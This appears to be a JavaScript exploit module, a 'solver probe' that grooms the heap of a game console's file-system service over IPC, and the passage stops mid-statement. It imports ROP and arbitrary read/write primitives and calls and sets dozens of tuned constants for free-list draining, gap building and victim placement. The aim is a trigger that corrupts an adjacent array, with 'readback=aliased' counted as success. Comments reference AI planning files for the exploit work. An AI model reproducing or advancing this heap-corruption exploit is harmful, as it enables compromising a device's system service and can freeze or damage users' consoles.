/*
 * Solver probe: build N = 1 below the target array, then sweep the drain composition at the
 * floor aim.
 *
 * Phase 1 of llm/HEAP-SOLVER-PLAN.md. It runs the whole construction from
 * llm/HANDOFF-PLACEMENT.md, then the solver wave: release, commit, an ascending sweep of
 * drainer renames, two guard renames and the trigger, with the aim at the short distance
 * 0x340. The sweep
 * exists because the class-42 free list's f cannot be read over IPC: the wave absorbs it one
 * chunk at a time, from f = 0 up, and the readback is the verdict.
 * Every attempt uses the only aim that cannot cross the array for any run size.
 *
 * Every step log names its action, so a run's order reads straight off the log. Two readings
 * move between boots: the lake's remainder above the keep, and the settle's cadence for the
 * boundary passes; the rest is byte-exact once the entry reads 0x3A15C0.
 *
 * A `readback=aliased` is the hit. The dose lines around the sweep are diagnostics -- they say
 * whether the guards carved a fresh class-42 page -- but the readback is the verdict, and a
 * miss at a short aim is a short write, which is safe. A cross is impossible by construction
 * (llm/SOLVER-GUIDELINES.md, ALLOC-19).
 *
 * The trigger fires on the payload's poll of the launch bytes -- once every drainer and guard
 * rename has been handed to the service -- and the counter reads follow the shot. Reading
 * before it put a payload round trip inside the window, and once the wave's parked requests
 * saturate the service's handler pool that round trip costs milliseconds and lets the guards
 * finish before the copy allocates.
 *
 * Usage: npm run send -- --entry examples/probe-solver.mjs <console-ip>
 *        npm run example:probe-solver:logs -- <console-ip>
 *
 * Every buffer address a read uses comes from a validated reply. The loader's read64 kills the
 * process on an unmapped address and V8 cannot catch it, so a single unchecked
 * `packet + reply.data` is enough to lose the game.
 */

import coreRuntime from "../src/core/runtime.mjs";
import {nulWrites} from "../src/core/helpers/wave.mjs";
import {DRAIN_CHUNKS_PER_LONG, classifyLanding, decideSweepAction, judgeAdjacency, planDrainComposition,
    settledLevel, SETTLE_MAX_POLLS, SETTLE_POLL_MS, SYNCHRONIZER_PERMANENT_INDEX} from "./probe-solver-f.mjs";
/*
 * `log` comes from the live global lookup on purpose: the visuals patch reassigns
 * `globalThis.log` at run time, and a destructured import from the core API map would hold
 * the pre-patch function forever -- tools/bundle.mjs documents the same trap for the relay
 * wrap. Every probe line therefore flows through whatever `globalThis.log` is right now.
 */
import {log} from "../src/core/logger.mjs";
import {installLoaderLogPatch} from "../src/core/visuals.mjs";

const {
    allocPage,
    applyCmifContext,
    beginAllocationTracking,
    borrowThreadScheduling,
    buildRawFrame,
    call_rop,
    cloneObject,
    closeDomainObjectNow,
    closeRawThread,
    closeReservationGroup,
    closeHandle,
    cmifReply,
    createRawWorker,
    endAllocationTracking,
    F_SignalToAddress,
    F_Sleep,
    F_Tick,
    F_WaitForAddress,
    frameArgSlot,
    freeTrackedAllocations,
    GADGET_MEMCPY,
    GADGET_MEMSET,
    getCurrentThreadId,
    getMountHandle,
    IPC_SEND_DISPATCHER,
    ipcCommit,
    ipcCreateDirectory,
    ipcCreateFile,
    ipcDeleteDirectoryRecursively,
    ipcOpenFile,
    ipcStorageRead,
    listGameThreads,
    pauseGameThreads,
    resumeGameThreads,
    SVC_GetThreadId,
    SVC_SetThreadActivity,
    SVC_SetThreadPriority,
    write8,
    write32,
    normalizedPath,
    openContentStorage,
    openFspSession,
    openReservationGroup,
    prepPacket,
    RAW_THREAD_STACK_SIZE,
    read8,
    read32,
    read64,
    readFrameResult,
    sendIPC,
    startRawWorker,
    ticksToUs,
    waitMs,
    waitRawThread,
    write16,
    write64,
    writeDomainRequestHeader,
    writeStr,
    writeXDesc
} = coreRuntime;

const PACKET_BYTES = 0x2000;
const PAGE_OBJECTS = 128;
const OBJECT_BYTES = 0x20;
const EXPECTED_PAGE_BYTES = PAGE_OBJECTS * OBJECT_BYTES;
const SETTLE_MS = 5;
/* How long the heap is given to hand its pages back, and in what steps: 20 x 50 ms. */
/*
 * Recovery is asynchronous and needs the game to run, so the wait is generous and the curve is
 * logged: one second was not enough after a run that closed fourteen hundred objects, and a
 * refusal costs a reboot. Six seconds of yielding costs nothing in a probe.
 */
const RECOVERY_ATTEMPTS = 60;
const RECOVERY_MS = 100;
/* Attempts between two points of the recovery curve in the log. */
const RECOVERY_LOG_EVERY = 10;
/*
 * The trough gate. The menu's depth follows a U curve in time (deep right at boot while
 * the aftermath allocates, shallow at one to two minutes once it has drained, deep again
 * past five minutes when a periodic actor refills), and arrival c7 predicts the band on
 * every instrumented run: 0x6-0x8 read entries 71-89, 0x9-0xa read 188-293, 0x10+ read 372.
 * The probe polls c7 fast enough to catch the shallow window the moment it opens, logs the
 * curve once a second so a replay shows its shape, and hands the pipeline the first sample
 * that reads the shallow band. The wait is bounded: a boot that never reaches the band
 * launches anyway with its depth logged, because the drain and mix floors already refuse
 * what they cannot fund.
 */
const TROUGH_POLL_MS = 250;
const TROUGH_LOG_EVERY_MS = 1000;
const TROUGH_LAUNCH_C7_MAX = 0x8;
/*
 * Disabled: neither a quiet poll nor the arrival band predicts the arena level (ALLOC-34,
 * ALLOC-35), and the operator's settle timing after the cancelled save attempt is now the
 * controlled variable -- a payload-side wait on top of it only muddies that clock. The code
 * stays for a future protocol that wants the arrival burst waited out; the drain remains
 * the level oracle either way, and the deep-boot exit answers the level in ~6 s.
 */
const TROUGH_GATE_ENABLED = false;
const TROUGH_QUIET_POLLS = 8;
const TROUGH_WAIT_MAX_MS = 180000;
/* Pages that may stay missing at the end of a run and still count as recovered. */
const RECOVERY_SLACK = 0x10000;
/*
 * A full heap reads 0x3A15C0 at entry. Below this the previous run's pages have not come back
 * yet, and a groom measured against 264 pages describes a different heap entirely: the run
 * waits, then stops instead of grooming an unknown state.
 */
const ENTRY_FREE_MIN = 0x300000;
const DEVICE_OPEN_CMD = 400;
const GETENTRY_CMD = 7;
const PATH_BYTES = 0x301;
const PATH_CHARS = 0x300;
/*
 * Steps 1 and 6 both open class-51 objects on the root, and the fork prices them at 0x1DA0
 * (cmd 2) and 0x3530 (cmd 200). We measure 0x1B30 for cmd 200 and never tried cmd 2. This
 * sends both on the arena root, one command word apart, and reports the reply before it
 * trusts the cost.
 */
const HEAVY_CMD = 200;
const LIGHT_CMD = 2;

/*
 * The fork's grooming order, with our measured primitives. The counts are theirs; the
 * sizes are ours, because every class they rely on was measured on this build: cmd 400 is
 * 0x20, cmd 1200 is 0xD0, a content storage is 0x1B30.
 */
/*
 * The chain selector, the redesign's step 2 (REDESIGN-VICTIME-TOT.md). Off (the default):
 * the late chain runs exactly as it always has -- conditioning, groups, parking, hole, hold,
 * the sync-span apparatus, the slab spawn, the mix, the span release, the fill, the
 * recycle, the wave. On: runEarlyVictimPlacement places the victim right after the entry
 * drain's crossing at the cost of one mini, and every late block below its guard is
 * skipped. The late chain stays the reference; the early chain bets ALLOC-50's economy
 * (the deficit was the late drain's, not the placement's).
 */
const EARLY_VICTIM = true;

/*
 * The victim window's shape, from ALLOC-56's series. The hold pays the lake on its way to
 * the keep, so what survives for the window is the lake's REMAINDER -- ~160-480 chunks
 * across the measured boots, the game's churn refilling it between chained runs -- plus
 * each failed pass's landing curve (the closes return over ~2 s, the next pass races the
 * curve's tail, and the fronts at 20-78 are that race won mid-pass). A cap-160 pass
 * stops before the remainder is gone: 165508 drained 348 of ~400 in three passes, one
 * pass short of the front, and 165822 capped three times against a remainder past 480
 * (a 199-light crossing had eaten the budget first, leaving the hold only 0x5b7d0). The
 * cap now sits past the floor's own room (~195 lights above the wave's floor), so the
 * floor is the real guard and the cap only bounds a pass's serial seconds; a healthy
 * pass stops at its front long before either, and the front's own lights cost the keep
 * a fraction of the cap. The floor-bound passes drill ~180 chunks into the lake and the
 * later ones only ~96 (the returns refill the head), so the attempts rose to four
 * (eight passes counting the free ones): the churned chained lakes run ~550-600, and
 * 174833's three drilling passes stopped just short of the front.
 */
const EARLY_VICTIM_ATTEMPTS = 4;
/* The spins are the adaptive settle: the batch pass lands on its own ~5 s cadence, and a
 * 400 ms spin polls it without spending an attempt. The loop's bound grew to four spins
 * per attempt to cover the cadence. */
const EARLY_WINDOW_SETTLE_MS = 400;
/* A pass spends only once the free has recovered this much above the floor: less means the
 * landing is still in flight and the pass would eat it mid-flight (log 194623, the
 * e2/e3/e4 treadmill passes). */
const EARLY_PASS_RECOVER_BYTES = 0x60000;
/*
 * Three floor passes, and the third now runs on its own fresh arena. The passes are independent
 * draws from the same stock distribution, not a deepening of one drill: a failed pass closes its
 * lights, and the landing measurement puts the free back within 2 ms, so pass N starts from the
 * same level pass 1 did (measured 0x2177d0 vs 0x217990, keys 2026-12-10). The corpus confirms it
 * -- pass 2 fronts at 18 % against pass 1's 17 %. The rate per run is therefore 1 - (1 - p)^n:
 * at p = 0.17, two passes buy 31 %, three buy 43 %. That is the cheapest lever left, because a
 * pass costs no net coverage and only server time.
 */
const EARLY_WINDOW_FLOOR_BUDGET = 4;
/* The prime's dose: the observed releases that shifted a front early ran 172-232 lights, so 180
 * sits inside that band. It costs 180 opens plus 180 closes (about 5 s) and returns every byte.
 *
 * Off since 2026-12-11. Its job was the front's INDEX, not the shot: the last three runs
 * skipped it and the window still fronted (104, 36, 169) and the shot completed. When it does
 * run, its ~90 three-page slabs are freed at its close -- after the run, before the release --
 * so if the run anchor has not taken the run they are the bin-3 head and the front carves a
 * prime slab (N != 1). The prime is a competitor first and an accelerator second; it comes
 * back once the run anchor's carve and the front timing are measured separately.
 */
const EARLY_PRIME_PASS_ONE = false;
const EARLY_PRIME_LIGHTS = 180;
/* The partition probe: one light per population arena, after the run's outcome is decided. */
const PARTITION_PROBE = true;
const PARTITION_PROBE_ARENAS = 8;
const EARLY_FINE_MAX_LIGHTS = 400;
/* The faucet can put a chunk on the freelist's head between the boundary and the anchor
 * (measured: the coin flip lost at ~40 chunks a second, log 162916) -- two extra holders
 * give the boundary's span three chances to survive its close. They are the chunk-recycle
 * mechanism's defence and are skipped when EARLY_RETURN_RECARVE is on: a dissolving slab
 * does not want anything held in it. */
const EARLY_ANCHOR_EXTRAS = 2;
/*
 * The run anchor (2026-12-11). The prime runs after P and frees ~90 three-page blocks; the
 * window's front carves the head of the three-page bin, so it carves a prime slab above P
 * instead of the run P left above itself. One class-13 group (cmd 1200, exactly one
 * three-page slab) takes the run right after the fill, holds it through the prime, then
 * closes: the run is the last three-page block freed before the window, so the front takes
 * it. The class-42 top-up runs while the run is held, so the front's path scratch is served
 * from a live chunk and does not split the run with a one-page carve.
 */
const EARLY_RUN_ANCHOR = true;
const EARLY_RUN_ANCHOR_TOPUP = true;
/*
 * The return-recarve (2026-12-11), on since the first proven miss. The chunk recycle keeps
 * the boundary's slab alive with anchors and lets the victim take the freed chunks by LIFO;
 * the free order is not ours, so the data array can land on chunk 3 -- the 12:39 run proved
 * the geometry (c=4, N=1) and still read original at 0x340, which is the k signature. The
 * return-recarve lets the slab dissolve and reopens the victim in the same frame: the buddy
 * hands the same three-page block back and the victim's four arrays take chunks 0..3 in
 * allocation order, so the data array's chunk is the storage's own order and the aim stops
 * depending on the recycle's LIFO.
 *
 * The stock drain (2026-12-12). The no-anchor form failed on the clean boot: the take read
 * +0x3D80/+0x7F30 because the class-51 stock still had chunks from the window's earlier
 * lights, so the victim's open never carved the boundary's returned page. The anchor now
 * holds the boundary's slab's four free chunks and is closed with the boundary in the same
 * frame, and one parity light fills the earlier lights' odd slab's four: the victim's open
 * then finds the class empty and carves the boundary's page. The take's delta is positive by
 * the anchor's four closed chunks (about +0x14D0), so the fresh gate is that band, not the
 * no-anchor's -0x330. No dust cover: a faucet deposit in the slab would keep it alive and
 * fall back to the chunk recycle.
 *
 * The run anchor still does not carve (the class-13 stock holds 118+ free chunks), but the
 * prime is off, so nothing frees a three-page block after the run: it is the bin-3 head and
 * the boundary's slab is the run. The recarve therefore still targets P+0x1000; the anchor
 * becomes the guard again only when the prime or a game free can take that head.
 */
const EARLY_RETURN_RECARVE = true;
/* The recarve's take band: the close of the boundary and the anchor (8 chunks) against the
 * victim's open (4 arrays), about +0x14D0. The recycle's near-zero (+0x10/+0xC0) sits below
 * the floor; a missed stock drain (+0x3D80 and above) sits above the ceiling. */
const RECARVE_TAKE_FLOOR = 0x800;
const RECARVE_TAKE_CEILING = 0x2500;
/* The recarve probes: the anchor's open delta, the parity extra's delta, and the closes'
 * own frame before the open, so the page's return and the stock's chunks are separated in
 * the counter instead of guessed. Diagnostic only; the production take uses the atomic
 * closeOpen frame. */
const RECARVE_PROBE = true;

/*
 * The manufactured gap and the extent pressure (PLACE-27), the fork's two steps in one. The gap
 * is a burst of GAP_PAGES pages plus a fence: closing the burst parks its pages, and the fence
 * refill takes the bottom one, so the run above it is GAP_PAGES pages with a live slab
 * underneath that forbids coalescing downward. The pressure then eats every smaller extent, and
 * its overshoot can shrink the gap by GAP_PAGES - 4 pages without moving the geometry: P is
 * carved at the gap's free base and the victim's three-page slab right above it.
 *
 * The session budget is the binding one: one arena carries BULK_OBJECT_LIMIT objects, so 40
 * pages is eleven arenas. The 13:40 drain froze the console at 27 arenas (ALLOC-65 measured 38
 * on another boot, with no error code before the death), so SESSION_CEILING keeps the whole
 * chain well under it: a refusal costs a run, crossing costs a console.
 */
/*
 * Four pages, not six (2026-12-11). The run anchor needs the gap to be exact: four pages of
 * burst plus its border objects make five pages, the fence takes one, P takes one, and the
 * three pages above P are exactly one class-51 slab. At six the run is five pages; the
 * front's three-page request is then only the best-fit if no exact three-page block exists,
 * which the prime guarantees is false. The run anchor holds the three-page run across the
 * prime, so the pressure no longer has to clear every short extent for the geometry: the
 * run is the last three-page block freed before the window.
 */
const GAP_PAGES = 4;
const GAP_EDGE = 33;
const PRESSURE_PAGES = 8;
/*
 * The second lever: cmd 1200 groups. A group is 59 objects of 0xD0, one three-page slab, so each
 * group competes for exactly the extent the victim's slab wants, and a batched burst carries
 * 480 objects (eight groups, 24 pages) in one session against the class-2 route's 3.75 pages.
 * Forty groups are 120 pages for five arenas.
 *
 * 2026-12-11, the dose comes down to 20. The groups are the direct competitor for the front: the
 * request it makes is three pages, and the gap is six pages holding fence 1 + P 1 + the slab 3,
 * so the extents to clear run from three to four pages -- a handful, not forty. Each group costs
 * 2.5 lights of room, and room is what the window drills, so twenty groups hand back 34 lights
 * (window start 0x2184d0 -> 0x2544d0, room 232 -> 266) and lift the prime's own ceiling. The
 * geometry is not left to trust: the fence, page P and the fill each log `exact` when the run
 * lands inside the gap, and the victim's address is checked every run.
 *
 * The earlier buddy test raised 20 -> 40 and saw nothing, which is consistent: if twenty groups
 * already clear every three-page extent, forty buys no geometry and only pays room.
 */
const PRESSURE_GROUPS = 20;
const GROUP_CMD = 1200;
const GROUP_OBJECT_BYTES = 208;
const GROUP_PAGE_BYTES = 0x3000;
/*
 * The keep is DERIVED from the entry (2026-12-11). It used to be a constant page count,
 * which silently assumed a 3.8 MB heap: on a boot that arrives with 3.3 MB the fixed keep left
 * the hold too little to eat, and the freelist stayed full -- the failure a user on a different
 * boot would have hit first. The rule is now `keep = entry - dose`, so the dose survives any
 * heap, and the room absorbs the difference. When the entry cannot pay both, the keep is raised
 * to `floor + population + apparatus + minimum room` and the dose shrinks instead: the run logs
 * which branch won, so a lean boot announces its own degradation. What does NOT scale is the
 * apparatus: the floors and the two pages are absolute, which is why the squeeze grows faster
 * than the heap shrinks.
 */
/*
 * The hold's dose, in lights: what it must eat between the entry and the keep. This is the step
 * that empties the class-51 freelist before the gap is built, so its size is the geometry's, not
 * the heap's -- it must not move when a user's boot hands us less free memory. 186 is the dose
 * the 2026-12-11 runs were tuned at (hold `bulk=186/186`).
 */
const EARLY_HOLD_DOSE_LIGHTS = 186;
/* The window's minimum room, in lights: below this the drill is not worth starting. */
const EARLY_WINDOW_ROOM_MIN_LIGHTS = 120;
/* What the apparatus occupies above the window's floor: the gap burst's net, page P, the fence. */
const EARLY_APPARATUS_BYTES = 0x2000;
const SESSION_CEILING = 20;

/*
 * Live fsp-srv sessions this run opened. The pool's ceiling is a crash, not an error code, so
 * every bulk population checks the budget before it creates arenas.
 */
let liveSessions = 0;
/*
 * EXP-POP-01: the window's lights on a disposable session. A failed pass's arena is torn
 * down whole, one close that destroys its domain table and every light on it, instead of N
 * object closes, and the next pass re-mines on a second arena. Three now: the floor budget bails
 * on the third, and each pass wants its own class-51 supply (ALLOC-75 -- the stock is partitioned
 * per session, so re-mining on a used arena re-faces lights that table already served). Both were
 * created before the hold, so nothing allocates between page P's fill and the class-51 carve: the
 * aim assumes the first free run above P is untouched at that moment. The session ceiling bounds
 * this: three arenas push the run to roughly 20/20, which is why PRESSURE_PAGES pays for the third.
 */
const DISPOSABLE_WINDOW = true;
const WINDOW_ARENA_COUNT = 4;

/*
 * The conditioning is lights-only: the eight storages the fork's shape opened cost ~0.31 s
 * of serialized server work each for the ~32 span chunks they held, and a light holds the
 * same chunk at 13.5 ms (the step's own point is that they share the class). Forty lights
 * hold what eight lights plus eight storages used to hold, and the storm's window is two
 * seconds shorter for it (measured 2026-12-09: conditioning 2.58 s of a 7.7 s exposure).
 */
const ORDER = {
    light: 40,
    heavy: 0,
    groups: 8,
    groupObjects: 59,
    parkingPages: 11,
    holePages: 15,
    holeTail: 33,
    /*
     * The control reservation keeps the fork's permanent index, but its size is computed: the
     * burst has to hold the page P, the filling of P, and every page the target span will ask
     * for above it. Whatever the burst holds beyond P is retired before the span opens, so the
     * room the span carves is the room this count reserved, not whatever the heap happened to
     * leave. `synchronizerObjects` is therefore filled in from the plan at run time.
     */
    synchronizerObjects: 0,
    /*
     * The page's last slot, which is the only index that keeps the permanent in the first fresh
     * page for every entry state. The allocator serves the partial slab's free slots before it
     * carves a page, so the permanent leaves P as soon as its index is below the hole count;
     * that count is unreadable over IPC and ranges 0..127, so a mid-page index is sound only
     * for the shallower half of the states (PLACE-25, tools/test-solver-synchronizer.mjs).
     */
    synchronizerPermanent: SYNCHRONIZER_PERMANENT_INDEX,
    synchronizerFill: 127,
    targets: 15
};
/*
 * What one content storage costs in the FS heap, and the room the plan keeps above the target
 * span for the wave's own transients. Both are ours; the reference's equivalents are 0x3530 and
 * a shape calibrated on a different heap.
 */
const TARGET_BYTES_ESTIMATE = 0x1B30;
/*
 * The free floor: below it the sweep has no room for its own transients and the commit's
 * dirty blocks, and the service freezes under its working room (measured 2026-12-08, drain
 * 89, free ~0x67000). The phase mix stops there and the wave is skipped rather than fired
 * into starvation.
 *
 * 0x78000 measured 2026-12-08: the arena's bottom moves boot to boot (crossing at 385
 * chunks on the 14:46 boot, deeper than 417 on the 15:03 one), and every cached chunk of
 * that depth is paid from the wave's base. At 0x80000 the mix's budget capped the reachable
 * bottom at 418 and the 15:03 boot crossed nothing; each 0x1C60 of floor buys one more light
 * of coverage. The service's freeze floor (0x67000) caps how far this can go, and a
 * crossing that lands at this floor still leaves the wave about one attempt of base.
 *
 * 0x72000 tried on 2026-12-10 and reverted: the window's instrumented reads then stopped at
 * its own budget (201 lights, every serve cached) with no front, exactly as at 0x7E000, so the
 * three lights the move bought changed nothing. The free class-51 population sits above the
 * reach either way -- the budget was never the binding term, and the ladder keeps its margin.
 */
const WAVE_FREE_FLOOR_BYTES = 0x78000;
/*
 * The light's own cost, measured per open on this build: the counter's word for one
 * class-51 chunk taken out of the cache, plus the open's wire and bookkeeping.
 */
const LIGHT_BYTES_ESTIMATE = 0x1C48;
const COARSE_BATCH_LIGHTS = 64;
/*
 * The post-close landing watch. The closes answer with no CMIF body, and their free lands
 * deferred: measured at 500 ms, worth the full cost of the closed lights. The signal is the
 * pass's own starting free -- after the closes return everything, the counter is back where the
 * pass found it -- so the watch polls for that instead of sleeping a fixed time. Two seconds at
 * 200 ms bounds it; the jitter is the counter's own 0xC0.
 */
const CLOSE_LANDING_POLL_MS = 200;
const CLOSE_LANDING_POLLS = 10;
const COUNTER_JITTER_BYTES = 0xC0;
/*
 * The wait floor, on top of the landing poll. Its mechanism claim is dead: the landing verdict
 * of log 200522 read the teardown's whole return at +2 ms and flat for the full 3 s, and the
 * pass that followed still floor-stopped at its budget cap (ALLOC-69) -- nothing settles
 * behind the counter. The measured effect stands with its mechanism unknown: the poll alone
 * crossed one run in five, the fixed three seconds crossed three in five. The living
 * hypothesis is eat time -- the game is live through the floor and eats the returned head
 * while we wait, the same storm the deep retry leans on.
 *
 * 2026-12-11: set to 1000 ms to test whether that effect scales with the wait. The record is
 * one crossing in five without a floor and three in five at 3000, so the wait is NOT free to
 * cut -- it is the difference between a fifth and three fifths of the passes crossing. If 1000
 * lands between those two, the effect is proportional and the floor is a time/hit-rate dial;
 * if 1000 reads like 3000, it is a threshold and 400 ms is worth trying; if it reads like no
 * floor at all, the three seconds were buying the effect and go back up.
 */
const CLOSE_SETTLE_FLOOR_MS = 1000;
/*
 * The landing curve (EXP-POP-01). cmd 1009 reports the minimum free since the last read and
 * clears on every call, so the sample taken right after the closes still reports the interval
 * that contains the pre-close low: a synchronous return and a deferred one produce the same
 * two-point trace. A tight series separates them. A synchronous return lifts the value at the
 * second sample whatever the spacing is; a deferred one waits for its delay, so the offset
 * where the lift appears is the delay, read to 2 ms at the fast end.
 */
const LANDING_CURVE = true;
const LANDING_CURVE_MS = [0, 2, 5, 10, 20, 50, 100, 200, 400, 1000];
/*
 * The landing verdict, measurement only: the close pass's own wait is the evidence window,
 * and the run's durations do not move. The curve keeps its offsets, the target polls keep
 * their cadence and their early exit, and the dead floor becomes a 100 ms sampling grid --
 * the nominal 3 s grows only by the reads' own round trips. Every closePassAndMeasure call
 * logs one verdict, so one run carries the release paths side by side: the entry drain's
 * retries (per-object closes), the window's first floor-stop (the arena teardown), and the
 * later floor-stops (per-object again). Read each against the pass that follows: a
 * "steps-late" or "steps-then-eaten" verdict says the wait left before the landing finished
 * (the fix is a landing-driven gate); an "eaten-after-max" verdict says the bytes came back
 * and the live game consumed them (the fix is not a wait); a "stable" verdict under a
 * treadmill pass is the old floor's claim caught in the act -- the class settles later than
 * the counter, and the signal to wait for is the pass's own serves, not the counter.
 */
const LANDING_VERDICT = true;
/* The floor's sampling step: fine enough to see an inter-tranche gap as a flat pair. */
const LANDING_VERDICT_STEP_MS = 100;
const LIGHT_TEMPLATE_STRIDE = 0x80;
const COARSE_TAIL_BYTES = 0x20000;
/*
 * The late drain's floors, at the mix, where the wave will actually see the state. The fine
 * phase stops above the wave's free floor plus the victim and the pin the recycle will
 * spend, so a boundary it finds leaves the wave's gate satisfied. That headroom was 0x6000
 * until 2026-12-11 and it was short: ALLOC-77 measured a front at the end of a room costing
 * 0x5790 (the fresh page) then 0x9330 (the placement), 0xAC70 in all, and one run placed its
 * victim and still lost the wave at `free=0x72d90 < 0x78000` for want of 0x4e70. The headroom
 * is now 0xB000, which costs 2.9 lights of reach and turns that class of run into a fired
 * wave. The coarse
 * phase leaves the fine a 0x20000 tail. The fine's own cap is the floor: a fixed count
 * cut a hunt short once (measured 2026-12-08 16:50: 64 lights stopped while the budget
 * allowed ~80), so the cap only guards a runaway and the floor does the stopping.
 */
const MIX_FINE_FLOOR_BYTES = WAVE_FREE_FLOOR_BYTES + 0xB000;
/*
 * The wave's own headroom above its floor, 2026-12-11. The floor was calibrated on the FILE
 * SYSTEM's working room, not on the wave's: the launch then allocates its guards, drainers and
 * clones on top. Two freezes bracket the numbers -- one wave launched with 0x2C90 of margin and
 * froze with `clones=0` (no room to clone), while every wave that completed had at least 0x1B810.
 * A 0x10000 margin therefore skips the starved launch and keeps every wave that ever worked.
 * It does not explain the other freeze (0x1da250 of margin, `clones=2`, WAVE-31): that one is
 * not a budget case, and no octet threshold separates it.
 */
const WAVE_LAUNCH_MARGIN_BYTES = 0x10000;
const MIX_FINE_MAX_LIGHTS = 256;
/*
 * The victim fill's runaway guard. The fill races the resistant thread's deposit: it drains
 * at ~74 lights/s (one open per 13.5 ms) while the deposit runs at R chunks/s, so touching
 * the bottom costs D * 74/(74-R) lights for a depth D -- and R measured 20/s on one boot
 * family and ~50/s on another (2026-12-09, log 123041: the fill needed ~66 lights, its floor
 * budget was 87, and a cap of 64 cut it at the line). The cap must sit above the race's worst
 * cost or it cuts wins, not runaways; the free floor stays the real stop.
 */
const FILL_MAX_LIGHTS = 128;
/*
 * The victim handoff's dust cover. The fill's last opens leave construction transients in
 * flight (the echo's sub-second lag, measured 2026-12-09: landings within ~0.3-1 s). Those
 * frees land on the class-51 free-list head, and any of them that lands between the
 * boundary's close and the victim's K-array allocation becomes the LIFO head instead of the
 * boundary's chunk: the victim would recycle the transient, its array lands one chunk off,
 * and the aim misses silently. No counter reads the chunk level (the free stays flat, the
 * class counters are page-level), so the only readable defence is time: pause past the
 * measured lag BEFORE closing the boundary, so the dust has landed underneath, and the
 * close puts the boundary back on top of the head for the victim to take. The wait moves no
 * budget -- nothing else runs under the freeze.
 */
const VICTIM_HANDOFF_SETTLE_MS = 600;
/*
 * The take loop's bound. The head's top decides what the victim gets, and the faucet can
 * land a deposit on it in the IPC gap between the boundary's close and the open -- the dust
 * cover cannot prevent that, it runs before the close. The failed take's close returns its
 * chunk DEFERRED, so the head underneath is untouched and chunk 0 stays on top: the next
 * take gets it. Three takes bound the loop; the misfire readings (0x2c40 x3, 0x63a0, 0x8100,
 * logs 174741/174815) all sit outside the clean band, and the one clean take (0x140, 165849)
 * never needed a second.
 */
const VICTIM_TAKE_ATTEMPTS = 3;
/*
 * The entry drain's guards, in lights. The span class's arena measured ~270 chunks
 * (2026-12-08) and each light is one chunk if the classes are shared, so the drain expects
 * its crossing near 270. The floor leaves the pipeline's untrimmable rooms standing: the
 * hold cannot give up what the burst, the parking and the wave's own working room need.
 */
/*
 * The admission rule, measured to its bones (2026-12-10, the full corpus): the crossing
 * depth is a RATE, not a gate. Across 125 early-chain runs, reaching the wave reads ~42%
 * under a crossing of 200, ~16% past it, 0% past 350 -- a soft gradient with both outcomes
 * in every band below it, and the same index 166 winning (log 200642) and losing
 * (log 191430) the same day. The six-sample base this frontier was cut from ("the band
 * 196-265 never won") is refuted: the corpus counts wins at 208, 214, 258, 274, 277, 289,
 * 302, 307 and 313. The refusal must not re-arm on that base; a frontier anywhere under
 * 350 throws away live boots. The mechanism is ALLOC-69/70's: the crossing photographs
 * the lake at the drain, while the window faces the lake PLUS the construction refill
 * (13-35 chunks/s) PLUS the closes' re-entry cadence. And "reaching the wave" is the
 * wrong target to gate on: all 33 fired runs read readback=original, so nothing predicts
 * the hit until E moves.
 */
const ADMISSION_MAX_CROSSING = 180;
/*
 * Deep crossings run on, and stay on (operator decision 2026-12-10, confirmed by the
 * corpus): the refusal's base is refuted -- nine wins past 180 in the ledger -- so
 * flipping it back would reject live boots for a rate. The ADMISSION note still fires so
 * every outcome stays attributable.
 */
const ADMISSION_REFUSE_DEEP_CROSSING = false;
const ENTRY_DRAIN_MAX_LIGHTS = 480;
/*
 * 0x110000 measured 2026-12-08: the arena's bottom sits near 425 light-chunks and the mix
 * must reach it, so the drain takes the lion's share (~372 lights) and the mix inherits a
 * tail of ~33 that fits well inside the wave's free floor. At 0x170000 the mix's headroom
 * ended two lights short of the bottom, twice. The starved base this floor once cost
 * (0x93870, hold trimmed to zero) is repaid by the span release's page return
 * (back=0x1B220 since the session close): the base lands near 0xAEA90, about four sweep
 * attempts above the service's working floor.
 */
const ENTRY_DRAIN_FLOOR_BYTES = 0x110000;
/*
 * The EARLY chain's own entry floor. 0x110000 was calibrated for the late chain, whose mix
 * inherits the drain's tail and dies on ~31 lights -- but the early chain rides a certified
 * crossing with the hold skipped (free < keep means nothing to eat) and the window facing a
 * remainder of ~0: a lake in [373, ~470] holds 2.6-3.2 Mo, leaves 0.6-1.2 free, and the
 * wave's gate (0x78000) still passes. The old floor refused that whole band blind -- "deep"
 * only ever measured lake >= 372, the cap hiding everything above it (five flat refusals on
 * logs 180410-181330 could have been 380 as well as 750). 0x9E000 sits one window-drill
 * room above MIX_FINE_FLOOR_BYTES: the drain certifies to ~470 lights, the window keeps its
 * floor, and a flat refusal at the new cap is the first honest reading of "past the band".
 */
/*
 * ...and 0x94000 covers the crest. The five flat refusals of log 183456-184130 measured the
 * standing stock at the cap's edge: every drain stopped at exactly 440 lights, the floor's
 * own bound, so the stock sits at ~441-475 -- a crest of 1-35 lights, not a mountain (the
 * treadmill decoded it: the flats re-ate our own returns, the slots drained on the boot's
 * first run). Each light of cap costs 7 KB of the window's room, but a CERTIFIED crossing
 * leaves a remainder of ~0, so the front comes at ~5-25 lights and the wave's gate still
 * reads 0.49-0.55 Mo free. The hold-cure was measured dead first: holding a light buys 192
 * bytes of net headroom (0x1C48 of certification saved for 0x1B48 of budget spent), so the
 * ~35-light crest would need ~730 held lights -- the game's allocations are the only
 * profitable ones because they are paid outside our window.
 */
const EARLY_ENTRY_DRAIN_FLOOR_BYTES = 0x94000;
/*
 * The short entry drain, 2026-12-10: the drain's depth does not reduce the stock the window
 * faces (ALLOC-75 -- the two draw from independent class-51 supplies, correlation r = +0.11
 * where a shared one would give -1), so every light the drain eats is coverage the window
 * loses. What the drain leaves behind it, the hold eats anyway: the window's room is
 * (min(keep, free after drain) - floor) / light, so a short drain alone changes nothing --
 * it only raises the CEILING on the keep, and the keep is the knob. Raised together, the
 * room goes from 117-175 lights to ~230. The drain keeps its diagnostic value as a coarse
 * lake reading; it stops being the gate, which is why the no-boundary exit no longer
 * refuses and the deep retries stand down.
 */
const SHORT_ENTRY_DRAIN = true;
const SHORT_ENTRY_DRAIN_FLOOR_BYTES = 0x2f0000;
/* Read by nothing else: with the drain off, the hold carries the whole `entry - keep` dose. */
const ENTRY_DRAIN = false;
/*
 * The one floor the pipeline's entry drain actually runs to, whichever chain the selector
 * armed. Every reader of the drain's level -- the drain call itself, and the deep retry's
 * recovery poll -- must share this single name: the poll once borrowed the late chain's
 * floor and stranded a lean boot under an unreachable target.
 */
const ACTIVE_ENTRY_DRAIN_FLOOR_BYTES = EARLY_VICTIM ?
